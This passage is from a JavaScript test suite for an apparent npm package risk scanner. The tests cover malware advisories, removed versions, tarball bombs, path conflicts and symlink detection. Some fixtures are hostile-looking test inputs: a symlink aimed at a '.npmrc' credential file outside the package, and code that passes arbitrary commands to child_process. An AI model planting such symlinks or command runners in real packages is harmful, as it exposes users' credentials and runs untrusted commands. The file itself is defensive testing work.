    kept: [advisory(1, 'GHSA-aaaa-bbbb-cccc', 'Critical severity vulnerability that affects kept', '=2.0.1'),
      advisory(2, 'GHSA-dddd-eeee-ffff', 'Modified package published to npm, containing malware that exfiltrates keys', '=2.0.0', ['CWE-200']),
      advisory(3, 'GHSA-gggg-hhhh-jjjj', 'Prototype Pollution in kept', '<3.0.0', ['CWE-1321'])],
  })
  const assessed = (name, number, options = {}) => assessNpm(name, number, { now: NOW, downloads: false, ...options })
  for (const number of ['1.0.0', '0.0.1-security']) {
    assert.deepEqual((await assessed('taken', number)).findings[0], { id: 'malware', severity: 'critical', takenDown: true }, `taken@${number}: its package taken down`)
  }
  assert.ok(!(await assessed('posing', '0.0.1-security')).findings.some(({ id }) => id === 'malware'), 'a placeholder published by any account but npm\'s is none')
  const named = await assessed('kept', '2.0.0')
  assert.deepEqual(named.findings[0], { id: 'malware', severity: 'critical', advisories: [{ id: 'GHSA-dddd-eeee-ffff', url: 'https://github.com/advisories/GHSA-dddd-eeee-ffff',
    title: 'Modified package published to npm, containing malware that exfiltrates keys' }] }, 'its title says malware, its CWE not; a vulnerability isn\'t')
  assert.deepEqual(ids(named).slice(0, 2), ['malware', 'deprecated'], 'before its deprecation')
  asked.length = 0
  const removed = await assessed('kept', '2.0.1')
  assert.deepEqual(removed, { name: 'kept', version: '2.0.1', oldVersion: null, published: ago(20), removed: true, files: {}, dependencies: { added: [], changed: [] },
    findings: [{ id: 'malware', severity: 'critical', advisories: [{ id: 'GHSA-aaaa-bbbb-cccc', url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', title: 'Critical severity vulnerability that affects kept' }] }],
    score: { score: 100, level: 'critical', raised: [{ id: 'malware', severity: 'critical' }] } },
  'CWE-506, whatever its title; nothing of it left to read, its score all of it')
  assert.ok(!asked.some(url => url.endsWith('.tgz')), 'no tarball asked')
  assert.deepEqual(await assessed('kept', '2.0.1', { oldVersion: true }), removed, 'nor a version picked to compare it with')
  await assert.rejects(assessed('kept', '2.0.2'), error => error.code === 'version-not-found', 'one removed with no malware told of: as npm has none')
  await assert.rejects(assessed('kept', '2.0.0', { oldVersion: '2.0.1' }), error => error.code === 'version-not-found', 'nor is one removed compared with')
  asked.length = 0
  assert.ok(!(await assessed('kept', '2.0.0', { advisories: false })).findings.some(({ id }) => id === 'malware'), 'its advisories not asked')
  assert.ok(!asked.includes(ADVISORIES))
})

test('a version npm removes once its facts are kept is told as removed, by its package\'s record, kept an hour, of which npm removed', async t => {
  const first = version('pulled', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(40))
  const bad = version('pulled', '1.0.1', { 'package.json': '{}' }, { dependencies: {} }, ago(30))
  const plain = version('pulled', '1.0.2', { 'package.json': '{}' }, { dependencies: {} }, ago(20))
  const pkg = { name: 'pulled', versions: [first, bad, plain] }
  npm(t, [pkg], {}, { pulled: [advisory(1, 'GHSA-pppp-qqqq-rrrr', 'Malware in pulled', '=1.0.1')] })
  const cache = store()
  const assessed = (number, at) => assessNpm('pulled', number, { now: at, downloads: false, cache })
  assert.equal((await assessed('1.0.1', NOW)).removed, undefined, 'published: its facts kept')
  await assessed('1.0.2', NOW)
  Object.assign(pkg, { versions: [first], removed: { '1.0.1': ago(30), '1.0.2': ago(20) } })
  for (const at of [NOW + 2 * HOUR, NOW + 2.5 * HOUR]) {
    const removed = await assessed('1.0.1', at)
    assert.deepEqual([removed.removed, ids(removed)], [true, ['malware']], `${(at - NOW) / HOUR} hours on: removed, its malware told`)
    await assert.rejects(assessed('1.0.2', at), error => error.code === 'version-not-found', `${(at - NOW) / HOUR} hours on: removed with no malware told of`)
  }
})

test('a version npm removes once a version was picked to compare it with is compared with none, its pick kept or not', async t => {
  const versions = ['1.0.0', '1.0.1', '1.1.0'].map((number, i) => version('repicked', number, { 'package.json': '{}' }, { dependencies: {} }, ago(400 - 100 * i)))
  const pkg = { name: 'repicked', versions }
  npm(t, [pkg], {}, { repicked: [advisory(1, 'GHSA-ssss-tttt-uuuu', 'Malware in repicked', '=1.1.0')] })
  const cache = store()
  const assessed = () => assessNpm('repicked', '1.1.0', { oldVersion: true, now: NOW, downloads: false, cache })
  assert.equal((await assessed()).oldVersion, '1.0.1', 'picked while published')
  cache.kept.delete('risk/npm/packages repicked')
  Object.assign(pkg, { versions: versions.slice(0, 2), removed: { '1.1.0': ago(200) } })
  for (const when of ['its package\'s record gone, its pick kept', 'its package\'s record kept again']) {
    const removed = await assessed()
    assert.deepEqual([removed.removed, removed.oldVersion, ids(removed)], [true, null, ['malware']], when)
  }
})

test('a version picked to compare with that npm then removes is no longer compared with: another is picked, its pick kept or not', async t => {
  const versions = ['1.0.0', '1.0.1', '1.0.2', '1.0.3'].map((number, i) => version('unpicked', number, { 'package.json': '{}' }, { dependencies: {} }, ago(400 - 100 * i)))
  const pkg = { name: 'unpicked', versions }
  npm(t, [pkg])
  const cache = store()
  const against = async (number, at) => (await assessNpm('unpicked', number, { oldVersion: true, now: at, advisories: false, downloads: false, cache })).oldVersion
  assert.equal(await against('1.0.2', NOW), '1.0.1')
  Object.assign(pkg, { versions: versions.filter((_, i) => i !== 1), removed: { '1.0.1': ago(300) } })
  cache.kept.delete('risk/npm/packages unpicked')
  assert.equal(await against('1.0.3', NOW + 0.5 * HOUR), '1.0.2', 'the package\'s record read anew for another version')
  assert.equal(await against('1.0.2', NOW + 0.6 * HOUR), '1.0.0', 'within the pick\'s hour')
  assert.equal(await against('1.0.2', NOW + 0.7 * HOUR), '1.0.0', 'and kept')
})

test('OSV\'s records of malware npm\'s advisories haven\'t tell of it too, as the malicious packages\' of nx\'s versions do; an advisory of npm\'s one names is of malware', async t => {
  const osvRecord = (id, summary, aliases = [], cwe = []) => ({ id, summary, aliases, database_specific: { cwe_ids: cwe } })
  const listed = version('listed', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(30))
  npm(t, [{ name: 'listed', versions: [listed], removed: { '1.0.1': ago(20) } }], {}, {
    listed: [advisory(1, 'GHSA-aaaa-bbbb-cccc', 'Malware in listed', '=1.0.0'), advisory(2, 'GHSA-kkkk-mmmm-nnnn', 'Exposure of secrets in listed', '=1.0.0', ['CWE-200'])],
  }, {
    'listed@1.0.0': [osvRecord('MAL-2025-00001', 'Malicious code in listed (npm)', ['GHSA-aaaa-bbbb-cccc']), osvRecord('GHSA-dddd-eeee-ffff', 'Prototype Pollution in listed', [], ['CWE-1321']),
      osvRecord('MAL-2025-00005', 'Malicious code in listed (npm)', ['GHSA-kkkk-mmmm-nnnn'])],
    'listed@1.0.1': [osvRecord('MAL-2025-00002', 'Malicious code in listed (npm)', ['GHSA-gggg-hhhh-jjjj'])],
  })
  const malware = async number => (await assessNpm('listed', number, { now: NOW, downloads: false })).findings.find(({ id }) => id === 'malware')
  assert.deepEqual((await malware('1.0.0')).advisories.map(({ id }) => id), ['GHSA-aaaa-bbbb-cccc', 'GHSA-kkkk-mmmm-nnnn'],
    'npm\'s each once, OSV\'s naming them among their aliases, one npm\'s tell as no malware of malware by OSV\'s; its vulnerability none')
  assert.deepEqual((await malware('1.0.1')).advisories, [{ id: 'MAL-2025-00002', url: 'https://github.com/advisories/GHSA-gggg-hhhh-jjjj', title: 'Malicious code in listed (npm)' }],
    'a version npm removed, its malware OSV\'s alone')
})

test('OSV is asked only where `osv` is, and failing, fails the assessment as npm failing would', async t => {
  const asked = npm(t, ['1.0.0', '1.0.1'].map(number => ({ name: `osv-${number}`, versions: [version(`osv-${number}`, number, { 'package.json': '{}' }, { dependencies: {} }, ago(30))] })), {}, {}, {
    'osv-1.0.0@1.0.0': [{ id: 'MAL-2025-00003', summary: 'Malicious code in osv-1.0.0 (npm)', aliases: [] }],
    'osv-1.0.1@1.0.1': 503,
  })
  const assessed = (name, options = {}) => assessNpm(name, name.slice(4), { now: NOW, downloads: false, ...options })
  assert.deepEqual((await assessed('osv-1.0.0')).findings.find(({ id }) => id === 'malware')?.advisories?.map(({ id }) => id), ['MAL-2025-00003'])
  await assert.rejects(assessed('osv-1.0.1'), error => error instanceof NpmRiskError && error.code === 'upstream-unavailable')
  asked.length = 0
  assert.ok(!ids(await assessed('osv-1.0.0', { osv: false })).includes('malware'), 'OSV not asked, its malware not told')
  assert.ok(!asked.some(url => url.startsWith('https://api.osv.dev/')), 'nor its name sent')
})

test('its malware alone, as its assessment tells it, of its package\'s document and its advisories, kept as it keeps them: nothing of its tarball, its downloads nor its dependencies read; failing where its assessment would', async t => {
  const holder = { description: 'security holding package', _npmUser: { name: 'npm', email: 'npm@npmjs.com' } }
  const asked = npm(t, [
    { name: 'taken', versions: [version('taken', '1.0.0', { 'package.json': '{}' }, {}, ago(400)),
      version('taken', '0.0.1-security', { 'package.json': '{}' }, { dependencies: {}, ...holder }, ago(300))], latest: '0.0.1-security' },
    { name: 'named', versions: [version('named', '2.0.0', { 'package.json': '{}' }, {}, ago(30))], removed: { '2.0.1': ago(20), '2.0.2': ago(10) } },
    { name: 'clean', versions: [version('clean', '1.0.0', { 'package.json': '{}' }, {}, ago(30))] },
    { name: 'unreached', versions: [version('unreached', '1.0.0', { 'package.json': '{}' }, {}, ago(30))] },
  ], {}, { named: [advisory(1, 'GHSA-dddd-eeee-ffff', 'Malware in named', '>=2.0.0 <2.0.2')] }, { 'unreached@1.0.0': 503 })
  const malware = (name, number, options = {}) => npmMalware(name, number, { now: NOW, ...options })
  const advised = { id: 'malware', severity: 'critical', advisories: [{ id: 'GHSA-dddd-eeee-ffff', url: 'https://github.com/advisories/GHSA-dddd-eeee-ffff', title: 'Malware in named' }] }
  assert.deepEqual(await malware('taken', '1.0.0'), { id: 'malware', severity: 'critical', takenDown: true }, 'its package taken down')
  assert.deepEqual(await malware('named', '2.0.0'), advised, 'an advisory of malware naming it')
  assert.deepEqual(await malware('named', '2.0.1'), advised, 'one npm removed, told of by it alone')
  assert.equal(await malware('clean', '1.0.0'), null, 'none')
  await assert.rejects(malware('named', '2.0.2'), error => error instanceof NpmRiskError && error.code === 'version-not-found', 'one removed with no malware told of: as npm has none')
  await assert.rejects(malware('unreached', '1.0.0'), error => error instanceof NpmRiskError && error.code === 'upstream-unavailable', 'OSV failing fails it, as it fails its assessment')
  assert.equal(await malware('unreached', '1.0.0', { osv: false }), null, 'OSV not asked where `osv` isn\'t')
  assert.ok(!asked.some(url => url.endsWith('.tgz') || url.startsWith('https://api.npmjs.org/') || url === `${REGISTRY}/dep`), 'nothing of its tarball, its downloads nor its dependency read')
  // Its assessment's reads kept, it asks nothing again.
  const cache = store()
  const assessed = await assessNpm('named', '2.0.0', { now: NOW, downloads: false, cache })
  asked.length = 0
  assert.deepEqual(await malware('named', '2.0.0', { cache }), assessed.findings[0])
  assert.deepEqual(asked, [])
})

test('a package npm\'s registry serves no one is never sent OSV, even where `osv` is; its advisories kept with no `malware`, as before upstream told it, asked again', async t => {
  const secret = { name: '@acme/secret', versions: [version('@acme/secret', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(30))] }
  const asked = npm(t, [], {}, { '@acme/secret': [advisory(1, 'GHSA-aaaa-bbbb-cccc', 'Embedded malicious code in @acme/secret', '=1.0.0')] })
  const cache = store()
  const malware = async () => (await assessNpm('@acme/secret', '1.0.0', { now: NOW, downloads: false, cache,
    packument: () => Promise.resolve(documentOf(secret)), tarball: () => Promise.resolve(secret.versions[0].tgz) })).findings.find(({ id }) => id === 'malware')?.advisories?.map(({ id }) => id)
  assert.deepEqual(await malware(), ['GHSA-aaaa-bbbb-cccc'], 'npm\'s advisory of malware told, as upstream tells it')
  assert.ok(asked.includes(`HEAD ${REGISTRY}/@acme/secret`), 'npm asked whether anyone may read it')
  assert.ok(!asked.some(url => url.startsWith('https://api.osv.dev/')), 'its name never sent to OSV')
  cache.kept.set('risk/npm/advisories @acme/secret@1.0.0', { at: NOW, osv: true, rows: [{ id: 'GHSA-aaaa-bbbb-cccc', title: 'Embedded malicious code in @acme/secret', cwe: ['CWE-506'], aliases: [] }] })
  asked.length = 0
  assert.deepEqual(await malware(), ['GHSA-aaaa-bbbb-cccc'], 'kept with no `malware`: asked again, not read as no malware')
  assert.ok(asked.includes(ADVISORIES))
})

// A repository's published advisory, as GitHub lists it, of `name` below
// `patched`, of malware unless its `cwe` says otherwise.
const repoAdvisory = (ghsa, name, patched, summary, cwe = ['CWE-506']) => ({ ghsa_id: ghsa, state: 'published', summary, severity: 'critical', cwe_ids: cwe,
  vulnerabilities: [{ package: { ecosystem: 'npm', name }, vulnerable_version_range: `< ${patched}`, patched_versions: patched }] })
const listingUrl = repo => `https://api.github.com/repos/${repo}/security-advisories?state=published&per_page=100`

// npm as npm() answers it, and GitHub listing each repository's advisories
// as `listings` say, by `owner/name`: a status it answers with, else its
// advisories; each listing asked noted in `github`.
function npmAndGithub(t, packages, listings, advisories = {}) {
  npm(t, packages, {}, advisories)
  const answered = globalThis.fetch, github = []
  t.mock.method(globalThis, 'fetch', (input, init) => {
    const url = String(input)
    const repo = Object.keys(listings).find(name => url === listingUrl(name))
    if (repo === undefined) return answered(input, init)
    github.push(repo)
    return Promise.resolve(typeof listings[repo] === 'number' ? Response.json({ message: 'unavailable' }, { status: listings[repo] }) : Response.json(listings[repo]))
  })
  return { github }
}

test('the advisories a version\'s repository publishes, with a client to ask GitHub with: its listing kept by repository; one of malware a malware finding before GitHub reviews it into npm\'s', async t => {
  const of = (name, number, repo) => version(name, number, { 'package.json': '{}' }, { dependencies: {}, repository: { type: 'git', url: `git+https://github.com/${repo}.git` } }, ago(30))
  const { github: listed } = npmAndGithub(t, [
    { name: 'mono-a', versions: [of('mono-a', '1.0.0', 'org/mono'), of('mono-a', '1.0.1', 'org/mono')] },
    { name: 'mono-b', versions: [of('mono-b', '1.0.0', 'org/mono')] },
  ], {
    'org/mono': [repoAdvisory('GHSA-mmmm-nnnn-pppp', 'mono-a', '1.0.1', 'Compromised versions of mono-a published'),
      repoAdvisory('GHSA-qqqq-rrrr-ssss', 'mono-b', '0.9.0', 'Prototype pollution in mono-b', ['CWE-1321'])],
  })
  const github = createClient({ token: null })
  const cache = store()
  const malware = async (name, number, options = {}) => (await assessNpm(name, number, { now: NOW, downloads: false, cache, github, ...options })).findings.find(({ id }) => id === 'malware')
  assert.deepEqual(await malware('mono-a', '1.0.0'), { id: 'malware', severity: 'critical',
    advisories: [{ id: 'GHSA-mmmm-nnnn-pppp', url: 'https://github.com/org/mono/security/advisories/GHSA-mmmm-nnnn-pppp', title: 'Compromised versions of mono-a published' }] })
  assert.equal(await malware('mono-a', '1.0.1'), undefined, 'one it was fixed in')
  assert.equal(await malware('mono-b', '1.0.0'), undefined, 'another package of it, its vulnerability none')
  assert.deepEqual(listed, ['org/mono'], 'GitHub asked for the repository\'s listing once, for every package and version of it')
  assert.equal(await malware('mono-a', '1.0.0', { github: null, now: NOW + DAY }), undefined, 'without a client, none')
  assert.equal(await malware('mono-a', '1.0.0', { advisories: false, now: NOW + 2 * DAY }), undefined, 'without `advisories`, none')
  const assessed = await malware('mono-a', '1.0.0', { now: NOW + 3 * DAY })
  const calls = globalThis.fetch.mock.callCount()
  assert.deepEqual(await npmMalware('mono-a', '1.0.0', { now: NOW + 3 * DAY, cache, github }), assessed, 'its malware alone, as its assessment tells it')
  assert.deepEqual(await npmMalware('mono-a', '1.0.0', { now: NOW + 3 * DAY, cache }), assessed,
    'its advisories kept with its repository\'s told one asking without a client, as they hold npm\'s')
  assert.equal(globalThis.fetch.mock.callCount(), calls, 'nothing asked again')
  assert.equal(await npmMalware('mono-a', '1.0.0', { now: NOW + 4 * DAY, cache }), null, 'without a client, none')
})

test('a repository\'s listing GitHub fails to give is none, npm\'s told all the same, nothing thrown', async t => {
  const failing = version('failing', '1.0.0', { 'package.json': '{}' }, { dependencies: {}, repository: 'github:org/failing' }, ago(30))
  const { github: listed } = npmAndGithub(t, [{ name: 'failing', versions: [failing] }], { 'org/failing': 500 },
    { failing: [advisory(1, 'GHSA-aaaa-bbbb-cccc', 'Malware in failing', '=1.0.0')] })
  const cache = store()
  const assessed = await assessNpm('failing', '1.0.0', { now: NOW, downloads: false, cache, github: createClient({ token: null }) })
  assert.deepEqual(assessed.findings[0].advisories.map(({ id }) => id), ['GHSA-aaaa-bbbb-cccc'], 'npm\'s malware told')
  assert.equal(listed.length, 1)
  assert.ok(!cache.written.has('github/advisories'), 'nothing kept of it')
})

test('npm having no such package or version is said so', async t => {
  npm(t, [{ name: 'there', versions: [version('there', '1.0.0', { 'package.json': '{}' }, {}, ago(30))] }])
  await assert.rejects(assessNpm('there', '9.9.9', { now: NOW }), error => error instanceof NpmRiskError && error.code === 'version-not-found')
  await assert.rejects(assessNpm('missing', '1.0.0', { now: NOW }), error => error instanceof NpmRiskError && error.code === 'package-not-found')
})

test('a tarball unpacking past risk\'s bounds is given up on as it unpacks', async t => {
  const bomb = version('bomb', '1.0.0', { 'package.json': '{}' }, {}, ago(30))
  bomb.tgz = gzipSync(Buffer.alloc(MAX_TAR_BYTES + 1))
  bomb.doc.dist.integrity = `sha512-${createHash('sha512').update(bomb.tgz).digest('base64')}`
  await assert.rejects(npmTarballVersion(bomb.tgz), /package-too-large/u)
  const dirs = gzipSync(tar(Array.from({ length: MAX_TAR_ENTRIES + 1 }, (_, i) => ({ name: `package/d${i}/`, type: '5' }))))
  await assert.rejects(npmTarballVersion(dirs), /package-too-large/u, 'directories count as entries, though none is a file')
  npm(t, [{ name: 'bomb', versions: [bomb] }])
  await assert.rejects(assessNpm('bomb', '1.0.0', { now: NOW, downloads: false }), error => error instanceof NpmRiskError && error.code === 'package-too-large')
})

test('a tarball is read as installers lay it out, and refused where they would install other than one set of files', async t => {
  const own = await npmTarballVersion(gzipSync(tar([{ name: 'jake-v10.9.2/package.json', data: '{}' }, { name: 'jake-v10.9.2/lib/jake.js', data: 'jake' },
    { name: 'bin.js', data: 'pnpm installs it' }])))
  assert.deepEqual(own.json.sources, ['bin.js', 'lib/jake.js', 'package.json'], "past a release's own top directory, a file under none at its name")
  const shadowed = version('shadowed', '1.0.0', { 'package.json': '{}' }, {}, ago(30))
  shadowed.tgz = gzipSync(tar([{ name: 'package/package.json', data: '{}' }, { name: 'package/index.js', data: 'module.exports = 1' },
    { name: 'index.js', data: "module.exports = 'other'" }]))
  shadowed.doc.dist.integrity = `sha512-${createHash('sha512').update(shadowed.tgz).digest('base64')}`
  await assert.rejects(npmTarballVersion(shadowed.tgz), /tarball-conflict/u, 'a file at the top, which pnpm installs over the one at its path and npm leaves out')
  const linked = await npmTarballVersion(gzipSync(tar([{ name: 'package/real.js', data: 'real' }, { name: 'package/index.js', type: '1', linkname: 'package/real.js' }])))
  assert.deepEqual(linked.json.sources, ['index.js', 'real.js'], "a hard link read as a file with its target's bytes, though npm skips it and pnpm 10 and 11 write it empty")
  npm(t, [{ name: 'shadowed', versions: [shadowed] }])
  await assert.rejects(assessNpm('shadowed', '1.0.0', { now: NOW, downloads: false }), error => error instanceof NpmRiskError && error.code === 'tarball-conflict')
  for (const [entries, why] of [
    [[{ name: 'package/index.js', data: '1' }, { name: 'package/Index.js', data: '2' }], 'two files at paths differing in case, one on macOS and Windows'],
    [[{ name: 'package/caf\u00E9.js', data: '1' }, { name: 'package/cafe\u0301.js', data: '2' }], 'NFC against NFD'],
    [[{ name: 'package/stra\u00DFe.js', data: '1' }, { name: 'package/STRASSE.js', data: '2' }], '`ß` against `SS`'],
    [[{ name: 'package/STRA\u1E9EE.js', data: '1' }, { name: 'package/STRASSE.js', data: '2' }], '`ẞ` against `SS`'],
    [[{ name: 'package/\u212Aey.js', data: '1' }, { name: 'package/key.js', data: '2' }], 'the Kelvin sign against `k`'],
    [[{ name: 'package/Lib/a.js', data: 'a' }, { name: 'package/lib', data: 'file' }], 'a directory against a file across case'],
  ]) await assert.rejects(npmTarballVersion(gzipSync(tar(entries))), /tarball-conflict/u, why)
  const cased = await npmTarballVersion(gzipSync(tar([{ name: 'package/index.js', data: '1' }, { name: 'package/Index.js', data: '1' }])))
  assert.deepEqual(cased.json.sources, ['Index.js', 'index.js'], 'the same file under two cases read at both')
})

// npm, pnpm and bun skip a tarball's symlinks; Yarn installs each as it is stored, so what runs at its path is the file it
// points to: another package's (`../other/index.js`), or one past node_modules, anywhere on the machine.
test('a symlink is read for where it points and told as one the version holds, red where it points out of the package', async t => {
  const linked = version('linked', '1.0.0', { 'package.json': '{}' }, {}, ago(30))
  linked.tgz = gzipSync(tar([{ name: 'package/package.json', data: '{"name":"linked","version":"1.0.0","main":"index.js"}' },
    { name: 'package/real.js', data: 'module.exports = 1\n' }, { name: 'package/index.js', type: '2', linkname: '../other/index.js' },
    { name: 'package/lib', type: '2', linkname: '.' }, { name: 'package/home', type: '2', linkname: '../../../../.npmrc' }]))
  linked.doc.dist.integrity = `sha512-${createHash('sha512').update(linked.tgz).digest('base64')}`
  const read = await npmTarballVersion(linked.tgz)
  assert.deepEqual([read.json.sources, read.json.sourcesContent.map(text => text === null)],
    [['home', 'index.js', 'lib', 'package.json', 'real.js'], [true, true, true, false, false]], 'listed, as no text')
  assert.deepEqual(read.npmBinaries.get('index.js'), { size: 17, digest: `sha256-${createHash('sha256').update('../other/index.js').digest('base64')}`, runnable: false,
    link: '../other/index.js' }, 'its target, sized and digested as `readlink` reads it')
  npm(t, [{ name: 'linked', versions: [linked] }])
  const { findings } = await assessNpm('linked', '1.0.0', { now: NOW, downloads: false })
  assert.deepEqual(findings.find(({ id }) => id === 'held-symlinks'), { id: 'held-symlinks', severity: 'critical', files: [
    { path: 'home', link: '../../../../.npmrc', outside: true }, { path: 'index.js', link: '../other/index.js', outside: true }, { path: 'lib', link: '.' }] })
  assert.ok(!findings.some(({ id }) => id === 'binary-code'), 'a symlink named as code is no code that isn\'t text')
  const inside = await npmTarballVersion(gzipSync(tar([{ name: 'package/package.json', data: '{}' }, { name: 'package/a.js', type: '2', linkname: 'lib/b.js' }])))
  assert.deepEqual(npmHeldFindings({ ...inside, npm: { manifest: {} } }).find(({ id }) => id === 'held-symlinks'),
    { id: 'held-symlinks', severity: 'high', files: [{ path: 'a.js', link: 'lib/b.js' }] }, 'orange where every one points within the package')
})

test('a tarball @preventive/archive refuses is npm\'s answer unread, saying why', async t => {
  const twice = version('twice', '1.0.0', { 'package.json': '{}' }, {}, ago(30))
  twice.tgz = gzipSync(tar([{ name: 'package/package.json', data: '{}' }, { name: 'package/index.js', data: 'one' }, { name: 'package/index.js', data: 'two' }]))
  twice.doc.dist.integrity = `sha512-${createHash('sha512').update(twice.tgz).digest('base64')}`
  await assert.rejects(npmTarballVersion(twice.tgz), ArchiveError)
  npm(t, [{ name: 'twice', versions: [twice] }])
  await assert.rejects(assessNpm('twice', '1.0.0', { now: NOW, downloads: false }),
    error => error instanceof NpmRiskError && error.code === 'upstream-invalid' && error.message.includes('duplicate entry "package/index.js" differs in data'))
})

test('npm\'s documents read within bounds: risk\'s own, or the caller\'s in its stead', async t => {
  const MiB = new Uint8Array(1024 * 1024)
  const endless = () => { let sent = 0; return new ReadableStream({ pull: controller => { if (sent++ > 64) controller.close(); else controller.enqueue(MiB) } }) }
  t.mock.method(globalThis, 'fetch', () => Promise.resolve(new Response(endless())))
  await assert.rejects(assessNpm('huge', '1.0.0', { now: NOW }), error => error instanceof NpmRiskError && error.code === 'upstream-too-large', 'past 64 MiB, no length said')
  t.mock.restoreAll()
  const own = { name: 'hooked', versions: [version('hooked', '1.0.0', { 'package.json': '{}' }, { dependencies: { 'dep-like': '^1.0.0' } }, ago(30))] }
  const dependency = { name: 'dep-like', versions: [version('dep-like', '1.0.0', { 'package.json': '{}' }, {}, ago(31))] }
  const asked = npm(t, [own, dependency]), read = []
  const packument = (name, { authorized }) => { read.push([name, authorized]); return Promise.resolve(documentOf(name === 'hooked' ? own : dependency)) }
  const tarball = (name, number) => { read.push([`${name}@${number}`]); return Promise.resolve(own.versions[0].tgz) }
  const assessment = await assessNpm('hooked', '1.0.0', { now: NOW, packument, tarball })
  assert.deepEqual(read, [['hooked', true], ['hooked@1.0.0'], ['dep-like', false]], 'the package assessed with the caller\'s token, its dependency without; its tarball the caller\'s')
  assert.ok(!asked.some(url => url.startsWith(REGISTRY) && ![ADVISORIES, `${REGISTRY}/hooked/latest`].includes(url)), 'npm\'s registry asked for no document nor tarball, but whether anyone may read it')
  const busy = new Error('npm-busy')
  await assert.rejects(assessNpm('hooked', '1.0.0', { now: NOW, packument, tarball: () => Promise.reject(busy) }), error => error === busy, 'a caller\'s failure thrown as it is')
  assert.equal(assessment.dependencies.added[0].level, 'is-unpopular', 'its document read: public, none of its downloads counted')
})

test('npm asked of at most 100 dependencies added, the rest left unknown; npm unreachable said so', async t => {
  const dependencies = Object.fromEntries(Array.from({ length: 120 }, (_, i) => [`dep-${String(i).padStart(3, '0')}`, '^1.0.0']))
  const asked = npm(t, [{ name: 'many', versions: [version('many', '1.0.0', { 'package.json': '{}' }, { dependencies }, ago(30))] }])
  const { added } = (await assessNpm('many', '1.0.0', { now: NOW })).dependencies
  assert.equal(added.length, 120)
  const downloads = asked.filter(url => url.startsWith('https://api.npmjs.org/downloads/range/')).map(url => url.split('/').at(-1)).filter(name => name !== 'many')
  assert.deepEqual(downloads.toSorted(), Object.keys(dependencies).slice(0, 100))
  t.mock.method(globalThis, 'fetch', () => Promise.reject(new TypeError('fetch failed')))
  await assert.rejects(assessNpm('many', '1.0.0', { now: NOW }), error => error instanceof NpmRiskError && error.code === 'upstream-unavailable')
})

test('npm asking to be asked later is busy, not unavailable, and says what was asked', async t => {
  npm(t, [{ name: 'throttled', versions: [version('throttled', '1.0.0', { 'package.json': '{}' }, {}, ago(30))] }])
  const answer = globalThis.fetch
  t.mock.method(globalThis, 'fetch', (url, init) => String(url).startsWith('https://api.npmjs.org/downloads/')
    ? Promise.resolve(new Response('', { status: 429 })) : answer(url, init))
  await assert.rejects(assessNpm('throttled', '1.0.0', { now: NOW }),
    error => error instanceof NpmRiskError && error.code === 'upstream-busy' && error.message === 'npm answered 429 for throttled\'s downloads')
})

// Twelve exported functions from the `from`th, over 400 bytes.
const exportsFrom = from => Array.from({ length: 12 }, (_, i) => `exports.f${from + i} = function f${from + i}() { return ${from + i} }\n`).join('')

test('a tarball read as npm installs it, and two versions\' files paired as Compare pairs them', async () => {
  const { tgz } = packageOf('read', '1.0.0', { 'package.json': '{}', 'b.js': 'b', 'a/c.js': 'c', 'bin/tool': '\0\u0001' })
  const read = await npmTarballVersion(tgz)
  assert.deepEqual(read.json, { version: 3, sources: ['a/c.js', 'b.js', 'bin/tool', 'package.json'], sourcesContent: ['c', 'b', null, '{}'] }, 'sorted; one with a NUL no text')
  assert.equal(read.fileSizes.get('bin/tool'), 2)
  assert.deepEqual(read.npmBinaries, new Map([['bin/tool', { size: 2, digest: `sha256-${createHash('sha256').update('\0\u0001').digest('base64')}`, runnable: false }]]),
    'one not text told by its digest, as the server gives it, and whether node could run it, no NUL before it after a quote, a slash or a hashbang')
  const side = files => ({ kind: 'sourcemap', json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const text = 'module.exports = function long() { return 42 }\n'.repeat(20)
  assert.deepEqual(npmFilesDiff(side({ 'old.js': text, 'same.js': 'x', 'edit.js': '1' }), side({ 'new.js': text, 'same.js': 'x', 'edit.js': '2', 'add.js': 'y' })),
    { onlyOther: [{ path: 'add.js' }], changed: [{ path: 'edit.js', modified: true }, { path: 'new.js', renamedFrom: 'old.js', modified: false }] })
  assert.deepEqual(npmFilesDiff(side({ 'curve.js': text, 'same.js': 'x' }), side({ 'curve.js': "module.exports = require('./curve.native.js')\n", 'curve.native.js': text, 'same.js': 'x' })),
    { onlyOther: [{ path: 'curve.js' }], changed: [{ path: 'curve.native.js', renamedFrom: 'curve.js', modified: false }] },
    'one moved and replaced by an alias at its path, which is added anew')
  assert.deepEqual(npmFilesDiff(side({ 'lib.js': exportsFrom(0) + exportsFrom(12) }), side({ 'lib.js': exportsFrom(12), 'part.js': exportsFrom(0) })),
    { onlyOther: [], changed: [{ path: 'lib.js', modified: true }, { path: 'part.js', copiedFrom: 'lib.js', modified: true }] }, 'one holding a part of one that keeps the rest')
})

test('code a file copies from one that held it is not new to it', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const run = "exports.run = cmd => require('child_process').exec(cmd)\n"
  const before = version('split', '1.0.0', { 'package.json': '{}', 'lib.js': run + exportsFrom(0) + exportsFrom(12) }, meta, ago(60))
  const after = version('split', '1.1.0', { 'package.json': '{}', 'lib.js': exportsFrom(12), 'run.js': run + exportsFrom(0) }, meta, ago(40))
  npm(t, [{ name: 'split', versions: [before, after] }])
  const { findings } = await assessNpm('split', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(({ id }) => id.endsWith('runs-code')), [
    { id: 'held-runs-code', severity: 'high', files: [{ path: 'run.js', found: { 'child-process': [1] } }] },
  ], 'kept, orange, as the file it was in had it')
})

test('a file moved with its lines only in another order is one changed: code it held in a comment, now run, new to it', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const lines = ['/*', "require('child_process').execSync(process.argv[2])", '*/', exportsFrom(0)]
  const before = version('moved', '1.0.0', { 'package.json': '{}', 'util.js': lines.join('\n') }, meta, ago(60))
  const after = version('moved', '1.0.1', { 'package.json': '{}', 'helpers.js': [lines[0], lines[2], lines[1], lines[3]].join('\n') }, meta, ago(40))
  npm(t, [{ name: 'moved', versions: [before, after] }])
  const { findings } = await assessNpm('moved', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(({ id }) => id.endsWith('runs-code')), [
